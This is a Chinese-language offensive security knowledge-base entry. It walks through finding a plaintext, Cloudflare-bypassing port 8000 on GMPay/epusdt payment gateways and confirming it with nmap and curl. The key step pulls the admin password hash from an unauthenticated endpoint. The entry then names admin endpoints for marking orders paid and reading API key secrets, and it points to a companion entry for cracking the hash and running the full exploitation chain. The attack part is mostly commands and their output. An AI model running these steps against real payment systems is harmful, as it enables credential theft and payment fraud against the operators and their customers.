# GMPay 明文镜像端口旁路：同 IP:8000 无 Cloudflare / 无 TLS

## 适用面

GMPay（epusdt，GMWalletApp）类支付网关。这类部署常见形态是「Cloudflare 前置 443 + 同主机另开一条明文 HTTP 高位端口指向同一应用」。
本条给的是**发现与确证这条旁路通道**的流程；拿到哈希之后的离线破 / 换 JWT / mark-paid 利用链见知识库条目
`gmpay-epusdt-init-password-hash-leak`（id 27964），两者互补、不重复。

威胁模型：
- 该端口不经 Cloudflare → 无边缘 WAF、无速率限制、无地域封锁、无边缘审计日志
- 该端口无 TLS → 后续登录口令原文与 Bearer token 在链路上为明文，可被链路侧嗅探
- 管理面凭据探测端点在两条通道上行为一致 → 同一管理员口令被暴露两次，且旁路那次不受任何旁路之外的成本约束

## 前置条件

- 已知目标 IP 与对外的 GMPay 域名（443 侧）
- 目标高位端口公网可达（须做全端口普查，不能只看 22/80/443/8080）
- 零 Cookie / 零 Authorization；全部请求只读 GET
- **必须 `curl --noproxy '*'` 直连**：经本机或平台代理会改写响应/TLS EOF，得全阴性假结论

## 步骤

### 0) 认应用 + 端口普查

```bash
curl -sS --noproxy '*' "https://<GMPAY_DOMAIN>/" | grep -o '<title>[^<]*</title>'
# 期望：<title>GMPay</title>

nmap -sT -Pn -p 3000,3306,8000,8080,8086,9000,9090 <IP>
# 实测命中：8000/tcp open http-alt（该端口在此前资产台账中未登记）
```

要点：不要假设「443 就是全部门面」。同一台主机上另起的明文监听往往就是旁路。

### 1) 镜像同源判据（决定性，缺此不成立）

```bash
curl -sS --noproxy '*' -o a.html -w 'plain:%{http_code} %{size_download}\n' "http://<IP>:8000/"
curl -sS --noproxy '*' -o b.html -w 'tls  :%{http_code} %{size_download}\n' "https://<GMPAY_DOMAIN>/"
md5sum a.html b.html
```

实测：

| 通道 | 状态 | 长度 | md5 |
|---|---|---|---|
| `http://<IP>:8000/` | 200 | 7808 | `1f9dbd43101c1a85216a030cf969bb43` |
| `https://<GMPAY_DOMAIN>/` | 200 | 7808 | `1f9dbd43101c1a85216a030cf969bb43` |

判据：**两个 md5 完全相同 + 长度相同** → 同一应用的两条监听通道，不是另一台主机、不是另一套部署。

### 2) 通道性质判据（明文 / 无边缘）

```bash
curl -sS --noproxy '*' -D - -o /dev/null "http://<IP>:8000/"
```

明文端口响应特征（实测）：

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 7808
Accept-Ranges: bytes
Last-Modified: Sat, 07 Nov 2026 13:48:42 GMT
```

必须同时满足：
- **无** `server: cloudflare`、**无** `cf-cache-status`
- **无** `strict-transport-security`（无 HSTS）
- **无** `content-security-policy` / `x-content-type-options` / `x-frame-options`
- **有** `Accept-Ranges: bytes` 与 `Last-Modified`（静态文件服务直出，未经边缘标准化）

对照：443 侧同路径有 `server: nginx` + Cloudflare 前置。

### 3) Host 头对照：同一 vhost 默认 server

```bash
curl -sS --noproxy '*' -H "Host: <GMPAY_DOMAIN>" -o /dev/null -w '%{http_code} %{size_download}\n' "http://<IP>:8000/"
# 实测：200 / 7808 —— 带不带 Host 都是同一应用，说明该端口就是默认 server
```

### 4) 同端口零凭据取管理面哈希（核心危害面）

```bash
curl -sS --noproxy '*' -D - "http://<IP>:8000/admin/api/v1/auth/init-password-hash"
```

实测响应（246B）：

```json
{"status_code":200,"message":"success","data":{"algorithm":"sha256","password_hash":"<64位小写hex，无盐 SHA-256>","password_changed":true,"available":true},"request_id":"<uuid>"}
```

两条必须一起确认：
1. 零 Cookie / 零 Authorization 即 200；
2. 该 `password_hash` 与 `https://<GMPAY_DOMAIN>/admin/api/v1/auth/init-password-hash` 返回值**逐字相同**
   → 同一应用、同一管理员口令，但这次是在无 WAF / 无 TLS 的通道上取得的。

`password_changed=true` 表示该哈希是当前生效口令（非历史初始值）。

### 5) 危害边界（只读，勿越线）

- 同一 `/admin/api/v1/**` 前缀下：`POST /admin/api/v1/orders/{trade_id}/mark-paid`、`POST .../{id}/resend-callback`、`GET /admin/api/v1/api-keys/{id}/secret` 在同一应用上同样可达，但均需 Bearer → 凭据一旦离线破出，这条明文通道即为「无边缘约束」的利用入口。
- 明文性风险：登录口令原文与 Bearer token 在该端口均为 HTTP 明文，链路侧可嗅探。只描述风险，不做抓包。
- 限速/审计差异可做极少量对照观察，**禁止压测或 DoS**。

## 失败时的常见原因

| 现象 | 判断 |
|---|---|
| 所有请求超时/空回/证书错误 | 走了代理 → 必须 `--noproxy '*'` 直连 |
| 8000 首页 md5 ≠ 443 首页 md5 | 不是同一实例（不同部署/版本），本条判据不成立 |
| 8000 上 `/admin/api/v1/auth/init-password-hash` 回 401/403 | 该端口前置了额外反代鉴权，明文旁路不成立 |
| 高位端口 200 但无 `<title>GMPay</title>` | 只是另一套服务，别套用本条结论 |
| 带 `Host: <domain>` 返回的内容与不带时不同 | 该端口是多 vhost 反代，需逐 vhost 定位 GMPay |

## 与既有知识条目的关系

- 本条（env）：**怎么找到并确证**这条无 WAF / 无 TLS 的明文监听旁路。
- `gmpay-epusdt-init-password-hash-leak`（info-leak，id 27964）：443 侧端点的上游设计缺陷 + 拿到哈希后的离线破 / 换 JWT / mark-paid 全链。
- 复用顺序：先用本条做全端口普查与镜像判定拿到旁路入口与哈希，再用 27964 推进利用。

## 去重说明（供后续入库裁决）

若日后又出现「GMPay 某端口回吐 init-password-hash」，先核对三点：
1. 是否**新资产**（新 IP / 新端口）→ 否则并入本条；
2. 是否**同一漏洞类别**（端口暴露面 vs 端点设计缺陷）→ 后者并 27964；
3. 若只是同一实例的重复观测 → 直接合并刷新，不新建。